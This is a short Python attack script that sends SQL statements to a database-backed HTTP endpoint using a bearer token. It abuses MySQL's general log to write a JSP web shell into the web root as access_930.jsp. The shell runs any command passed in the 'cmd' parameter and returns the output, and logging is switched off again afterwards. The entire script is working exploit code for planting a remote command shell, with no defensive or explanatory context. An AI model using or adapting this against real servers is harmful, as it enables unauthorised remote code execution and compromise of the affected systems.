import requests
import sys

endpoint, token = sys.argv[1:3]
session = requests.Session()
session.headers["Authorization"] = "Bearer " + token
statements = [
    "SET GLOBAL general_log_file := '/var/www/html/access_930.jsp'",
    "SET GLOBAL general_log := 1",
    "SELECT '<% Process p = Runtime.getRuntime().exec(request.getParameter(\"cmd\")); java.io.InputStream s = p.getInputStream(); int b; while ((b = s.read()) != -1) { out.write(b); } %>'",
    "SET GLOBAL general_log := 0",
]
for statement in statements:
    session.post(endpoint, json={"sql": statement}, timeout=20).raise_for_status()
